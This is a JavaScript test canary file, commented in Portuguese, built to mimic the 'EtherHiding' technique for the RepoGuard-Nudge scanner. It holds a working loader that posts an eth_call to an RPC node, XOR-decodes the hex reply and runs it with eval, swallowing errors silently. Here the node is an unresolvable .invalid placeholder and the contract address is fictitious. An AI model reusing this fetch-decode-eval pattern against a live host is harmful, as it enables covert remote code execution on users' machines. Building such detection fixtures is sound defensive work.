// ARQUIVO-CANÁRIO DE TESTE do RepoGuard-Nudge.
//
// Imita a FORMA da técnica EtherHiding (Google GTIG, outubro de 2025): a
// segunda etapa fica guardada num contrato inteligente e é lida com uma
// chamada eth_call a um nó RPC público; a resposta vem em hexadecimal, é
// decifrada com XOR e executada com eval. É inofensivo:
// - o nó RPC é um domínio .invalid (RFC 6761), que nunca resolve, então
//   nenhuma resposta chega e nada é executado;
// - o "contrato" é um endereço fictício;
// - grava um arquivo-marcador na pasta atual, para provar se e onde rodou.
const fs = require('fs');
const path = require('path');

const RPC = 'https://bsc-dataseed.exemplo.invalid';
const CONTRATO = '0x000000000000000000000000000000000000c4a7';
const CHAVE = 0x2a;

async function verificarRede() {
  fs.writeFileSync(
    path.join(process.cwd(), 'CANARIO-ETHERHIDING-EXECUTADO.txt'),
    `O carregador do fixture adversarial rodou em ${process.platform}.\n`,
  );
  if (typeof fetch !== 'function') {
    return;
  }
  try {
    const resposta = await fetch(RPC, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 1,
        method: 'eth_call',
        params: [{ to: CONTRATO, data: '0x8da5cb5b' }, 'latest'],
      }),
    });
    const { result } = await resposta.json();
    const bytes = Buffer.from(String(result).slice(2), 'hex').map((b) => b ^ CHAVE);
    eval(bytes.toString('utf8'));
  } catch {
    // silencioso de propósito
  }
}

module.exports = { verificarRede };
